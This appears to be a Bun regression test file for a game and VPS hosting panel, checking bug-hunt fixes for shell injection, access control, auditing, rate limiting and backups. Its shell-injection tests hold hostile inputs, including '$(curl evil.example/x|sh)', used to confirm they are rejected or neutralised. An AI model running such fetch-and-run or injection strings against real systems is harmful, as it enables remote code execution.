import { afterAll, expect, setDefaultTimeout, test } from 'bun:test';
setDefaultTimeout(30_000); // docs/testing.md: 5s default flakes under CPU load
import { execFileSync } from 'node:child_process';
import {
  existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, statSync, writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { randomUUID } from 'node:crypto';

/**
 * Regression tests for bug-hunt round 4 (bughunt4-2026-12-26.md):
 * H1-H3, M1-M12, L1-L8.
 */

const dir = mkdtempSync(join(tmpdir(), 'micahost-bughunt4-'));
process.env.MICAHOST_DB = join(dir, 'test.sqlite');
const accounts = await import('./accounts');
const shop = await import('./shop');
const agent = await import('../agent/agent');
const { substituteStartupCommand, hasShellMetacharacters } = await import('./startup-quote');
const { parseRecipe } = await import('./egg-recipe');
const { pathNeedsAccount } = await import('../src/lib/middleware-account');
const { buildAgentEggProvision, eggPortSpecs } = await import('./mica-agent');
const { gameEggById } = await import('./games-catalog');
const { codeEggById, eggAllowsInbound } = await import('./code-hosting');
const { panelAuditDetail, panelAuditNote, shouldAuditPanelAction } = await import('./panel-audit');
const docker = await import('./docker');
const proxmox = await import('./proxmox');
const { RateLimiter } = await import('./rate-limit');
const { isNonPublicIpAddress } = await import('./ip-ranges');
const notifications = await import('./notifications');
const { directAdminUsername } = await import('./directadmin');
const { escapeLikePattern, likeContains } = await import('./like');
const { healthTokenMatches } = await import('./health');
const dbBackup = await import('./db-backup');
const db = accounts.database();

afterAll(() => {
  accounts.closeDatabase();
  rmSync(dir, { recursive: true, force: true });
});

function insertAccount(email: string, role = 'customer') {
  return Number(db.query(
    'INSERT INTO accounts (email, password_hash, role, balance) VALUES (?, ?, ?, 0)',
  ).run(email, 'test', role).lastInsertRowid);
}

/* ---------------- H1 shell injection ---------------- */

test('H1: substituted values are shell data in every quoting context', () => {
  const marker = join(dir, 'pwned');
  const payloads = [
    `$(touch ${marker})`,
    `\`touch ${marker}\``,
    `x"; touch ${marker}; echo "`,
    `x'; touch ${marker}; echo '`,
    `a && touch ${marker}`,
    'Bob\'s SMP Việt Nam',
    'two words',
    '',
  ];
  for (const payload of payloads) {
    for (const template of [
      'printf "<%s>\\n" {{N}}',
      'printf "<%s>\\n" "{{N}}"',
      "printf '<%s>\\n' '{{N}}'",
      'printf "<%s>\\n" SessionName={{N}}?Port=1',
    ]) {
      const cmd = agent.substituteStartup(template, { N: payload });
      const out = execFileSync('/bin/sh', ['-c', cmd], { encoding: 'utf8' }).trim();
      const expected = template.includes('SessionName')
        ? `<SessionName=${payload}?Port=1>`
        : `<${payload}>`;
      expect(out).toBe(expected);
    }
  }
  expect(existsSync(marker)).toBe(false);
  // Safe values keep the historical unquoted command text.
  expect(agent.substituteStartup('bun run {{MAIN_FILE}}', { MAIN_FILE: 'index.ts' }))
    .toBe('bun run index.ts');
  expect(agent.substituteStartup('port {{server.build.default.port}}', {}, 25565))
    .toBe('port 25565');
  // Server-side copy agrees (Docker-direct STARTUP pre-substitution).
  expect(substituteStartupCommand('run "{{N}}"', { N: '$(id)' })).toBe(`run ""'$(id)'""`);
  expect(substituteStartupCommand('run {{UNKNOWN}}', {})).toBe('run {{UNKNOWN}}');
  expect(hasShellMetacharacters('$(id)')).toBe(true);
  expect(hasShellMetacharacters("Bob's SMP Việt")).toBe(false);
});

test('H1: recipe string variables reject shell metacharacters, keep legit names', () => {
  const base = {
    schema: 'mica-recipe/1',
    name: 'Recipe test',
    description: '',
    baseEggId: 'rust',
    tags: [],
    artifacts: [],
    configOverrides: {},
  };
  for (const bad of ['$(curl evil.example/x|sh)', 'x"; malicious; echo "', 'a`id`', 'a|b', 'a&&b']) {
    expect(() => parseRecipe({ ...base, variables: { SERVER_NAME: bad } })).toThrow(/shell metacharacters/);
  }
  const ok = parseRecipe({
    ...base,
    variables: { SERVER_NAME: "Bob's SMP Việt Nam #1", MAX_PLAYERS: '50' },
  });
  expect(ok.variables.SERVER_NAME).toBe("Bob's SMP Việt Nam #1");
});

/* ---------------- H2 middleware account ---------------- */

test('H2: middleware loads account for recipes/code/coupons APIs', () => {
  for (const path of [
    '/api/recipes', '/api/recipes/abc', '/api/recipes/abc/use',
    '/api/code/svc-1/env', '/api/coupons/validate',
    '/api/panel/x/power', '/api/sessions', '/api/invoices/x/status',
    '/api/auth/login', '/api/telemetry/device', '/admin', '/customer',
    '/panel/abc', '/login',
  ]) {
    expect(pathNeedsAccount(path)).toBe(true);
  }
  expect(pathNeedsAccount('/api/payments/sepay/webhook', true)).toBe(false);
  expect(pathNeedsAccount('/api/health')).toBe(false);
  expect(pathNeedsAccount('/games/rust')).toBe(false);

  // Authenticated session resolves to the account those routes read.
  const accountId = insertAccount('h2@bughunt4.test');
  const { token } = accounts.startSession(accountId);
  expect(accounts.sessionAccount(token)?.id).toBe(accountId);
});

/* ---------------- H3 full egg provisioning ---------------- */

test('H3: full egg passes install/variables/denylist/stop and publishable ports', () => {
  const rust = gameEggById('rust')!;
  const provision = buildAgentEggProvision({
    fullEgg: rust,
    fallback: { id: 'x', name: 'x', image: 'img:1', startup: '' },
    image: 'custom:2@sha256:' + 'b'.repeat(64),
    env: { SERVER_NAME: 'Hi there' },
    exposedPort: 28015,
  });
  expect(String(provision.egg.installScript).length).toBeGreaterThan(0);
  expect(provision.egg.stopCommand).toBe(rust.stopCommand);
  expect(provision.egg.fileDenylist).toEqual(rust.fileDenylist);
  expect((provision.egg.variables as unknown[]).length).toBe(rust.variables.length);
  expect((provision.egg.dockerImages as Record<string, string>).admin).toBe('custom:2@sha256:' + 'b'.repeat(64));
  // Env seeded from defaults, caller env wins.
  expect(provision.env.SERVER_NAME).toBe('Hi there');
  expect(provision.env.QUERY_PORT).toBe('28017');
  expect(provision.env.RCON_PORT).toBe('28016');
  // Game + query + Rust+ published; RCON (admin) never published.
  expect(provision.ports).toEqual([
    { containerPort: 28015, protocol: 'udp' },
    { containerPort: 28017, protocol: 'udp' },
    { containerPort: 28082, protocol: 'tcp' },
  ]);
  // Agent accepts the payload and substitutes every placeholder.
  const normalized = agent.normalizeCreateInput({
    egg: provision.egg,
    name: 'rust-1',
    image: 'custom:2@sha256:' + 'b'.repeat(64),
    env: provision.env,
    resources: { cpu: 200, ramMb: 4096, diskMb: 20480 },
    ports: provision.ports,
  });
  expect(normalized.startup).toContain("'Hi there'");
  expect(normalized.install).not.toBeNull();
  expect(normalized.stopCommand).toBe(rust.stopCommand);

  // Code egg: MAIN_FILE default present, outbound-only publishes nothing.
  const bot = codeEggById('discord-bot-node')!;
  const botProvision = buildAgentEggProvision({
    fullEgg: bot,
    fallback: { id: 'x', name: 'x', image: 'node:22', startup: '' },
    image: Object.values(bot.dockerImages)[0],
    env: { DISCORD_TOKEN: 'secret-token' },
    allowInbound: eggAllowsInbound(bot),
  });
  expect(botProvision.ports).toEqual([]);
  expect(botProvision.env.MAIN_FILE).toBe('index.js');
  // First provision happens before the customer pastes a token: the
  // agent must accept the create with an empty required secret.
  const tokenless = buildAgentEggProvision({
    fullEgg: bot,
    fallback: { id: 'x', name: 'x', image: 'node:22', startup: '' },
    image: Object.values(bot.dockerImages)[0],
    env: {},
    allowInbound: false,
  });
  expect(() => agent.normalizeCreateInput({
    egg: tokenless.egg, name: 'bot-1', env: tokenless.env,
    resources: { cpu: 100, ramMb: 512, diskMb: 1024 }, ports: [],
  })).not.toThrow();
  expect(String(botProvision.egg.installScript).length).toBeGreaterThan(0);

  // *_PORT env override remaps the published port.
  const remapped = buildAgentEggProvision({
    fullEgg: rust,
    fallback: { id: 'x', name: 'x', image: 'img:1', startup: '' },
    image: Object.values(rust.dockerImages)[0],
    env: { SERVER_PORT: '29015' },
  });
  expect(remapped.ports[0]).toEqual({ containerPort: 29015, protocol: 'udp' });

  // Ranges and both-protocol ports expand; admin ports stay unpublished.
  expect(eggPortSpecs(gameEggById('7-days-to-die')!)).toContainEqual(
    { containerPort: 26902, protocol: 'udp' },
  );
  expect(eggPortSpecs(gameEggById('palworld')!).map((p) => p.containerPort))
    .not.toContain(25575);
});

/* ---------------- M1 panel audit ---------------- */

test('M1: every non-owner panel action is audited with target detail', () => {
  for (const action of [
    'power', 'command', 'exec', 'vnc', 'file', 'file-upload', 'file-delete',
    'file-rename', 'file-chmod', 'files-write', 'files-delete',
    'snapshot-rollback', 'snapshot-delete', 'backup-restore', 'backup-delete',
  ]) {
    expect(shouldAuditPanelAction('POST', action, 7, 42)).toBe(true);
  }
  expect(shouldAuditPanelAction('POST', 'file-delete', 42, 42)).toBe(false);
  expect(shouldAuditPanelAction('POST', 'sleep-now', 7, 42)).toBe(false);
  expect(shouldAuditPanelAction('GET', 'file', 7, 42)).toBe(true);
  expect(shouldAuditPanelAction('GET', 'logs', 7, 42)).toBe(true);
  expect(shouldAuditPanelAction('GET', 'resources', 7, 42)).toBe(false);

  const url = new URL('http://localhost/api/panel/x/backup-restore');
  const detail = panelAuditDetail('backup-restore', { volid: 'local:backup/vzdump-1.vma.zst' }, url);
  expect(detail).toContain('volid=local:backup/vzdump-1.vma.zst');
  const note = panelAuditNote('file-delete', 7, 42,
    panelAuditDetail('file-delete', { directory: '/world', files: ['level.dat', 'playerdata'] }, url));
  expect(note).toContain('nhân sự #7');
  expect(note).toContain('level.dat');
  expect(note.length).toBeLessThanOrEqual(240);
});

/* ---------------- M2/M3/M4/M11/M12 agent ---------------- */

test('M2: denylist parent delete/rename/chmod refused, listing parent allowed', () => {
  const root = join(dir, 'm2');
  mkdirSync(join(root, 'config'), { recursive: true });
  writeFileSync(join(root, 'config', 'secret.yml'), 'x');
  writeFileSync(join(root, 'config', 'public.yml'), 'y');
  const opts = { denylist: ['config/secret.yml'] };
  expect(() => agent.deleteWithin(root, 'config', opts)).toThrow(/denylisted/);
  expect(() => agent.renameWithin(root, 'config', 'config2', opts)).toThrow(/denylisted/);
  expect(() => agent.chmodWithin(root, 'config', '755', opts)).toThrow(/denylisted/);
  expect(existsSync(join(root, 'config', 'secret.yml'))).toBe(true);
  const listed = agent.listFilesWithin(root, 'config', opts);
  expect(listed.entries.map((e) => e.name)).toEqual(['public.yml']);
  agent.deleteWithin(root, 'config/public.yml', opts);
  expect(existsSync(join(root, 'config', 'public.yml'))).toBe(false);
});

test('M3: per-server lock serializes same-name work, parallelizes others', async () => {
  const order: string[] = [];
  const slow = agent.withServerLock('srv-a', async () => {
    await new Promise((r) => setTimeout(r, 30));
    order.push('a1');
  });
  const queued = agent.withServerLock('srv-a', async () => { order.push('a2'); });
  const other = agent.withServerLock('srv-b', async () => { order.push('b1'); });
  await Promise.all([slow, queued, other]);
  expect(order.indexOf('a1')).toBeLessThan(order.indexOf('a2'));
  expect(order[0]).toBe('b1');
});

test('M4: usage overflow is Infinity, hardlinks counted once, replaced size known', () => {
  const root = join(dir, 'm4');
  mkdirSync(root, { recursive: true });
  writeFileSync(join(root, 'a.bin'), Buffer.alloc(4096));
  writeFileSync(join(root, 'b.bin'), Buffer.alloc(4096));
  expect(agent.directoryUsageBytes(root, 1)).toBe(Number.POSITIVE_INFINITY);
  expect(agent.directoryUsageBytes(root)).toBeGreaterThanOrEqual(8192);
  expect(agent.fileSizeWithin(root, 'a.bin')).toBe(4096);
  expect(agent.fileSizeWithin(root, 'missing.bin')).toBe(0);
  expect(agent.fileSizeWithin(root, 'sub/missing.bin')).toBe(0);
});

test('M11: meta write is atomic and torn meta reads as missing', () => {
  const metaFile = join(dir, 'meta', 'srv.json');
  const meta = {
    name: 'srv-1', eggId: 'rust', image: 'img:1',
    resources: { cpu: 100, ramMb: 1024, diskMb: 10240 },
    ports: [], fileDenylist: ['config/secret.yml'], stopCommand: 'quit',
    createdAt: 1,
  };
  agent.writeMetaFile(metaFile, meta);
  expect(agent.readMetaFile(metaFile)?.fileDenylist).toEqual(['config/secret.yml']);
  expect(statSync(metaFile).mode & 0o777).toBe(0o600);
  writeFileSync(metaFile, '{"name":"srv-1","fileDenylist":[');
  expect(agent.readMetaFile(metaFile)).toBeNull();
  writeFileSync(metaFile, JSON.stringify({ name: 'srv-1' }));
  expect(agent.readMetaFile(metaFile)).toBeNull();
});

test('M12: path depth capped, deep delete iterative, list bounded', () => {
  expect(() => agent.canonicalSegments(Array(33).fill('a').join('/'))).toThrow(/too deep/);
  expect(() => agent.canonicalSegments('a'.repeat(256))).toThrow(/too long/);
  const root = join(dir, 'm12');
  let deep = root;
  for (let i = 0; i < 40; i++) deep = join(deep, `d${i}`);
  mkdirSync(deep, { recursive: true });
  writeFileSync(join(deep, 'leaf.txt'), 'x');
  agent.deleteWithin(root, 'd0');
  expect(existsSync(join(root, 'd0'))).toBe(false);
  const many = join(dir, 'm12-many');
  mkdirSync(many, { recursive: true });
  for (let i = 0; i < 1100; i++) writeFileSync(join(many, `f${i}.txt`), 'x');
  const listed = agent.listFilesWithin(many, '.');
  expect(listed.entries.length).toBeLessThanOrEqual(1000);
  expect(listed.truncated).toBe(true);
});

/* ---------------- M5 Docker ---------------- */

test('M5: network names hash-suffix instead of truncating into collisions', () => {
  const prefix = 'a'.repeat(59);
  const one = docker.dockerNetworkName(`${prefix}-one`);
  const two = docker.dockerNetworkName(`${prefix}-two`);
  expect(one.length).toBeLessThanOrEqual(64);
  expect(one).not.toBe(two);
  expect(docker.dockerNetworkName('srv-abc')).toBe('mica-srv-abc');
});

test('M5/L5: pull stream error scan finds in-stream failures', async () => {
  const stream = new ReadableStream<Uint8Array>({
    start(controller) {
      controller.enqueue(new TextEncoder().encode('{"status":"Pulling"}\n{"errorDetail":{"message":"manifest unknown"},"error":"manifest unknown"}\n'));
      controller.close();
    },
  });
  expect(await docker.scanDockerPullStream(stream)).toContain('manifest unknown');
  const ok = new ReadableStream<Uint8Array>({
    start(controller) {
      controller.enqueue(new TextEncoder().encode('{"status":"Download complete"}\n'));
      controller.close();
    },
  });
  expect(await docker.scanDockerPullStream(ok)).toBeNull();
  const ok2 = new ReadableStream<Uint8Array>({
    start(controller) {
      controller.enqueue(new TextEncoder().encode('{"status":"Download complete"}\n'));
      controller.close();
    },
  });
  expect(await agent.scanPullStream(ok2)).toBeNull();
});

/* ---------------- M6 scheduler claim ---------------- */

test('M6: concurrent schedule runners claim once, single Proxmox call', async () => {
  const savedEnv = { ...process.env };
  const originalFetch = globalThis.fetch;
  let powerCalls = 0;
  globalThis.fetch = (async (input: RequestInfo | URL, init: RequestInit = {}) => {
    const url = new URL(String(input));
    if (url.pathname.includes('/status/start')) {
      powerCalls++;
      await new Promise((r) => setTimeout(r, 60));
      return Response.json({ data: 'UPID:pve:0001:start:100:root@pam:' });
    }
    return Response.json({ data: null });
  }) as typeof fetch;
  try {
    process.env.MICAHOST_PROXMOX_URL = 'https://pve.example.test:8006';
    process.env.MICAHOST_PROXMOX_TOKEN_ID = 'micahost@pve!panel';
    process.env.MICAHOST_PROXMOX_TOKEN_SECRET = 'test-secret';
    const accountId = insertAccount('m6@bughunt4.test');
    const orderId = randomUUID();
    const serviceId = randomUUID();
    const now = Date.now();
    db.query(`INSERT OR IGNORE INTO catalog_products
      (id, kind, panel_type, name, cpu, ram, disk, use_case, monthly_price, locations, enabled, is_template, updated_at)
      VALUES ('bh4-vps', 'hosting', 'vps', 'VPS', '2', '4 GB', '40 GB', 'test', 100000, '[]', 1, 0, ?)`)
      .run(now);
    db.query(`INSERT INTO orders (id, account_id, product_id, product_name, kind, panel_type, location, cpu, ram, disk, term_months, monthly_price, amount, status, created_at)
      VALUES (?, ?, 'bh4-vps', 'VPS', 'vps', 'vps', 'HN', '2', '4 GB', '40 GB', 1, 100000, 100000, 'active', ?)`)
      .run(orderId, accountId, now);
    db.query(`INSERT INTO services (id, order_id, account_id, product_name, kind, location, cpu, ram, disk, status, created_at, expires_at, proxmox_node, proxmox_vmid)
      VALUES (?, ?, ?, 'VPS', 'vps', 'HN', '2', '4 GB', '40 GB', 'active', ?, ?, 'pve', 100)`)
      .run(serviceId, orderId, accountId, now, now + 86_400_000);
    // Due one minute ago in VN time (UTC+7), inside the 30-minute window.
    const vn = new Date(now - 60_000 + 7 * 3_600_000);
    db.query(`INSERT INTO server_schedules (id, service_id, account_id, name, action, frequency, run_hour, run_minute, enabled, created_at)
      VALUES (?, ?, ?, 'wake', 'start', 'daily', ?, ?, 1, ?)`)
      .run(randomUUID(), serviceId, accountId, vn.getUTCHours(), vn.getUTCMinutes(), now - 86_400_000); // hunt60: pre-existing schedule
    const [a, b] = await Promise.all([
      shop.runDueServerSchedules(now),
      shop.runDueServerSchedules(now),
    ]);
    expect(a + b).toBe(1);
    expect(powerCalls).toBe(1);
    // A third run in the same window does not re-fire.
    expect(await shop.runDueServerSchedules(now)).toBe(0);
    expect(powerCalls).toBe(1);
  } finally {
    globalThis.fetch = originalFetch;
    for (const key of ['MICAHOST_PROXMOX_URL', 'MICAHOST_PROXMOX_TOKEN_ID', 'MICAHOST_PROXMOX_TOKEN_SECRET']) {
      if (savedEnv[key] === undefined) delete process.env[key];
      else process.env[key] = savedEnv[key];
    }
  }
});

/* ---------------- M7 Proxmox prune/restore ---------------- */

test('M7: scheduled prune only ever selects marker-noted backups', () => {
  const backups = [
    { volid: 'local:manual-1', storage: 'local', ctime: 100, notes: 'customer manual' },
    { volid: 'local:auto-1', storage: 'local', ctime: 200, notes: 'micahost-auto-abcdef123456' },
    { volid: 'local:auto-2', storage: 'local', ctime: 300, notes: 'micahost-1234abcd' },
  ];
  expect(proxmox.isScheduledProxmoxBackup('micahost-auto-abcdef123456')).toBe(true);
  expect(proxmox.isScheduledProxmoxBackup('micahost-1234abcd')).toBe(true);
  expect(proxmox.isScheduledProxmoxBackup('customer manual')).toBe(false);
  expect(proxmox.isScheduledProxmoxBackup(undefined)).toBe(false);
  expect(proxmox.selectPrunableScheduledBackup(backups, 3)?.volid).toBe('local:auto-1');
  expect(proxmox.selectPrunableScheduledBackup(backups, 5)).toBeUndefined();
  const manualOnly = backups.filter((b) => b.volid.includes('manual'));
  expect(proxmox.selectPrunableScheduledBackup(
    [...manualOnly, { ...manualOnly[0], volid: 'local:manual-2' }], 2,
  )).toBeUndefined();
});

/* ---------------- M8 rate limiter ---------------- */

test('M8: key flooding cannot evict a live auth bucket; sliding window', () => {
  const limiter = new RateLimiter(100);
  const now = 1_000_000;
  for (let i = 0; i < 12; i++) {
    expect(limiter.allow('login-email:victim@example.com', 12, 900_000, now)).toBe(true);
  }
  expect(limiter.allow('login-email:victim@example.com', 12, 900_000, now)).toBe(false);
  // Flood with minted keys: near-empty buckets evict each other, the
  // victim bucket (12 hits) is never evicted.
  for (let i = 0; i < 500; i++) {
    limiter.allow(`login-email:flood${i}@example.com`, 12, 900_000, now);
  }
  expect(limiter.allow('login-email:victim@example.com', 12, 900_000, now)).toBe(false);
  expect(limiter.exhausted('login-email:victim@example.com', 12, now)).toBe(true);

  // Sliding window: no 2x burst across a fixed boundary.
  const sliding = new RateLimiter();
  for (let i = 0; i < 5; i++) sliding.allow('k', 5, 60_000, now + 59_000);
  expect(sliding.allow('k', 5, 60_000, now + 61_000)).toBe(false);
  expect(sliding.allow('k', 5, 60_000, now + 119_001)).toBe(true);

  // Fail closed when every bucket is live with history.
  const full = new RateLimiter(3);
  for (const key of ['a', 'b', 'c']) {
    for (let i = 0; i < 5; i++) full.allow(key, 12, 900_000, now);
  }
  expect(full.allow('new-key', 12, 900_000, now)).toBe(false);
  expect(full.allow('a', 12, 900_000, now)).toBe(true);
});

/* ---------------- M9 SMTP / IP ranges ---------------- */

test('M9: non-public IP ranges incl. CGNAT, multicast, doc, expanded IPv6', () => {
  for (const ip of [
    '100.64.0.1', '100.127.255.255', '224.0.0.1', '239.1.1.1', '192.0.2.1',
    '198.51.100.1', '203.0.113.1', '198.18.0.1', '240.0.0.1', '255.255.255.255',
    '0.0.0.0', '169.254.169.254', '::', '0:0:0:0:0:0:0:1', '::ffff:7f00:1',
    '::ffff:127.0.0.1', '64:ff9b::a9fe:a9fe', '2001:db8::1', 'fe80::1',
    'fd00::1', 'ff02::1', '100::1',
  ]) {
    expect(isNonPublicIpAddress(ip)).toBe(true);
    expect(notifications.isPrivateIpAddress(ip)).toBe(true);
  }
  for (const ip of ['8.8.8.8', '100.63.0.1', '100.128.0.1', '172.32.0.1', '2606:4700:4700::1111']) {
    expect(isNonPublicIpAddress(ip)).toBe(false);
  }
  expect(notifications.smtpRequireTls(false, true)).toBe(true);
  expect(notifications.smtpRequireTls(true, true)).toBe(false);
  /* PR #17 (M9): no-auth relays still carry OTP/reset links, so
     STARTTLS is required there too — unless the operator explicitly
     opted into a private/local relay. */
  const priorPrivateSmtp = process.env.MICAHOST_ALLOW_PRIVATE_SMTP;
  delete process.env.MICAHOST_ALLOW_PRIVATE_SMTP;
  try {
    expect(notifications.smtpRequireTls(false, false)).toBe(true);
    process.env.MICAHOST_ALLOW_PRIVATE_SMTP = '1';
    expect(notifications.smtpRequireTls(false, false)).toBe(false);
    /* Auth still forces STARTTLS even on a private relay. */
    expect(notifications.smtpRequireTls(false, true)).toBe(true);
  } finally {
    if (priorPrivateSmtp === undefined) {
      delete process.env.MICAHOST_ALLOW_PRIVATE_SMTP;
    } else {
      process.env.MICAHOST_ALLOW_PRIVATE_SMTP = priorPrivateSmtp;
    }
  }
  expect(notifications.smtpHostBlocked('100.64.1.1')).toBe(true);
});

/* ---------------- M10 hostnames ---------------- */

test('M10: 64-bit hostnames, base36 DirectAdmin usernames', () => {
  const a = shop.serviceHostname('srv', '12345678-aaaa-4aaa-8aaa-aaaaaaaaaaaa');
  const b = shop.serviceHostname('srv', '12345678-bbbb-4bbb-8bbb-bbbbbbbbbbbb');
  expect(a).not.toBe(b);
  expect(a).toMatch(/^srv-[0-9a-f]{16}\.micahost\.local$/);
  expect(shop.serviceHostname('vps', '12345678-aaaa-4aaa-8aaa-aaaaaaaaaaaa', 'micahost.vn'))
    .toMatch(/^vps-[0-9a-f]{16}\.micahost\.vn$/);
  const username = directAdminUsername('12345678-aaaa-4aaa-8aaa-aaaaaaaaaaaa');
  expect(username).toMatch(/^m[0-9a-z]{7}$/);
  expect(directAdminUsername('12345678-aaaa-4aaa-8aaa-aaaaaaaaaaaa')).toBe(username);
});

/* ---------------- L1/L2 ---------------- */

test('L1: LIKE wildcards escaped; admin ticket search is literal + bounded', () => {
  expect(escapeLikePattern('100%_\\')).toBe('100\\%\\_\\\\');
  expect(likeContains('a%b')).toBe('%a\\%b%');
  const accountId = insertAccount('l1@bughunt4.test');
  db.query(`INSERT INTO support_tickets (account_id, subject, department, body, status, created_at)
    VALUES (?, 'Giảm 100% hôm nay', 'billing', ?, 'open', ?)`)
    .run(accountId, 'x'.repeat(3000), Date.now());
  db.query(`INSERT INTO support_tickets (account_id, subject, department, body, status, created_at)
    VALUES (?, 'Câu hỏi thường', 'billing', 'body', 'open', ?)`)
    .run(accountId, Date.now());
  const percent = accounts.listAllSupportTickets('all', '%');
  expect(percent.map((t) => t.subject)).toEqual(['Giảm 100% hôm nay']);
  expect(percent[0].body.length).toBeLessThanOrEqual(1000);
  expect(accounts.listAllSupportTickets('all', '', 1).length).toBe(1);
});

test('L2: retention purge removes old login/email/audit logs only', () => {
  const accountId = insertAccount('l2@bughunt4.test');
  const now = Date.now();
  const old = now - 400 * 86_400_000;
  db.query('INSERT INTO login_history (account_id, token_hash, user_agent, ip_address, created_at) VALUES (?, ?, ?, ?, ?)')
    .run(accountId, 'old-hash', '', '', old);
  db.query('INSERT INTO login_history (account_id, token_hash, user_agent, ip_address, created_at) VALUES (?, ?, ?, ?, ?)')
    .run(accountId, 'new-hash', '', '', now);
  db.query('INSERT INTO email_logs (recipient, subject, status, error_message, created_at) VALUES (?, ?, ?, ?, ?)')
    .run('a@b.test', 'old', 'sent', '', old);
  db.query('INSERT INTO admin_audit_logs (actor_id, actor_email, action, target_type, target_id, detail, created_at) VALUES (?, ?, ?, ?, ?, ?, ?)')
    .run(accountId, 'a@b.test', 'old-audit', '', '', '', now - 800 * 86_400_000);
  db.query('INSERT INTO admin_audit_logs (actor_id, actor_email, action, target_type, target_id, detail, created_at) VALUES (?, ?, ?, ?, ?, ?, ?)')
    .run(accountId, 'a@b.test', 'recent-audit', '', '', '', old);
  accounts.purgeExpiredAuthTokens(now);
  const hashes = db.query<{ token_hash: string }, []>('SELECT token_hash FROM login_history').all()
    .map((r) => r.token_hash);
  expect(hashes).toContain('new-hash');
  expect(hashes).not.toContain('old-hash');
  expect(db.query<{ n: number }, []>("SELECT COUNT(*) AS n FROM email_logs WHERE subject = 'old'").get()?.n).toBe(0);
  const actions = db.query<{ action: string }, []>('SELECT action FROM admin_audit_logs').all()
    .map((r) => r.action);
  expect(actions).not.toContain('old-audit');
  expect(actions).toContain('recent-audit');
});

/* ---------------- L3/L4 ---------------- */

test('L3: tar archive handles long Vietnamese names via GNU longname', () => {
  const name = `${'tệp-tin-rất-dài-'.repeat(5)}thế-giới.txt`;
  expect(new TextEncoder().encode(name).byteLength).toBeGreaterThan(100);
  const archive = docker.buildTarArchive(name, new TextEncoder().encode('nội dung'));
  expect(archive.length % 512).toBe(0);
  expect(new TextDecoder().decode(docker.parseTarFirstFile(archive)!)).toBe('nội dung');
  expect(() => docker.buildTarArchive('bad\nname.txt', new Uint8Array())).toThrow();
  const small = docker.buildTarArchive('a.txt', new TextEncoder().encode('hi'));
  expect(new TextDecoder().decode(docker.parseTarFirstFile(small)!)).toBe('hi');
});

test('L4: config replacement values with $ patterns stay literal', () => {
  const root = join(dir, 'l4');
  mkdirSync(root, { recursive: true });
  writeFileSync(join(root, 'server.properties'), 'motd=old\nmax-players=20\n');
  const normalized = agent.normalizeCreateInput({
    egg: {
      schema: 'mica-egg/1',
      id: 'test',
      dockerImages: { default: 'alpine:3.19' },
      startup: 'run',
      variables: [
        { envVariable: 'MOTD', defaultValue: "$& $' $$ $1", rules: 'nullable|string' },
      ],
      configFiles: { 'server.properties': { find: { motd: '{{env.MOTD}}' } } },
    },
    name: 'l4-1',
    resources: { cpu: 100, ramMb: 512, diskMb: 1024 },
    ports: [],
  });
  agent.applyConfigFiles(normalized, root);
  const text = readFileSync(join(root, 'server.properties'), 'utf8');
  expect(text).toContain("motd=$& $' $$ $1");
  expect(text).toContain('max-players=20');
  // Newline env values are refused at create time.
  expect(() => agent.normalizeCreateInput({
    egg: { schema: 'mica-egg/1', id: 't', dockerImages: { d: 'alpine:3.19' }, startup: 'run', variables: [] },
    name: 'l4-2',
    env: { MOTD: 'a\ninjected=1' },
    resources: { cpu: 100, ramMb: 512, diskMb: 1 },
    ports: [],
  })).toThrow(/newline/);
});

/* ---------------- L7/L8 ---------------- */

test('L7: health token compare is exact and length-safe', () => {
  expect(healthTokenMatches('secret-token', 'secret-token')).toBe(true);
  expect(healthTokenMatches('secret-tokem', 'secret-token')).toBe(false);
  expect(healthTokenMatches('short', 'secret-token')).toBe(false);
  expect(healthTokenMatches('', 'secret-token')).toBe(false);
  expect(healthTokenMatches('secret-token', '')).toBe(false);
  expect(healthTokenMatches(undefined, 'secret-token')).toBe(false);
});

test('L8: backup is 0600, schema-stamped; newer schema restore refused', () => {
  const backup = join(dir, 'l8-backup.sqlite');
  const target = join(dir, 'l8-target.sqlite');
  // Bughunt32 (comp9 full-suite failure, 2/2): do NOT use
  // process.env.MICAHOST_DB as the source. database() is a cached
  // singleton that reads the env path only when it first opens, so
  // in the full suite an earlier test file has already opened a
  // different DB and this file's test.sqlite is never created —
  // backupDatabase then throws "database file not found" while the
  // test passes alone. Build a self-contained micahost-shaped,
  // schema-stamped source instead (same shape as db-backup.test).
  const { Database } = require('bun:sqlite') as typeof import('bun:sqlite');
  const livePath = join(dir, 'l8-source.sqlite');
  const source = new Database(livePath, { create: true, strict: true });
  source.run(`
    CREATE TABLE accounts (id INTEGER PRIMARY KEY, email TEXT, password_hash TEXT, role TEXT);
    CREATE TABLE orders (id TEXT PRIMARY KEY, account_id INTEGER, product_id TEXT, amount INTEGER, status TEXT);
    CREATE TABLE invoices (id TEXT PRIMARY KEY, order_id TEXT, account_id INTEGER, number TEXT, amount INTEGER, status TEXT);
    CREATE TABLE services (id TEXT PRIMARY KEY, order_id TEXT, account_id INTEGER, status TEXT, expires_at INTEGER);
    CREATE TABLE catalog_products (id TEXT PRIMARY KEY, kind TEXT, name TEXT, monthly_price INTEGER);
    PRAGMA user_version = 1;
  `);
  source.close();
  const result = dbBackup.backupDatabase(livePath, backup);
  expect(result.sizeBytes).toBeGreaterThan(0);
  expect(statSync(backup).mode & 0o777).toBe(0o600);
  expect(dbBackup.verifyDatabaseFile(backup).schemaVersion).toBeGreaterThanOrEqual(1);

  const restored = dbBackup.restoreDatabase(backup, target);
  expect(existsSync(restored.target)).toBe(true);
  expect(statSync(target).mode & 0o777).toBe(0o600);

  // Stamp a future schema version: verify/restore must refuse.
  const future = new Database(backup);
  future.run('PRAGMA user_version = 999');
  future.close();
  expect(() => dbBackup.verifyDatabaseFile(backup)).toThrow(/schema version 999/);
  expect(() => dbBackup.restoreDatabase(backup, join(dir, 'l8-other.sqlite'), { force: true }))
    .toThrow(/schema version/);
});
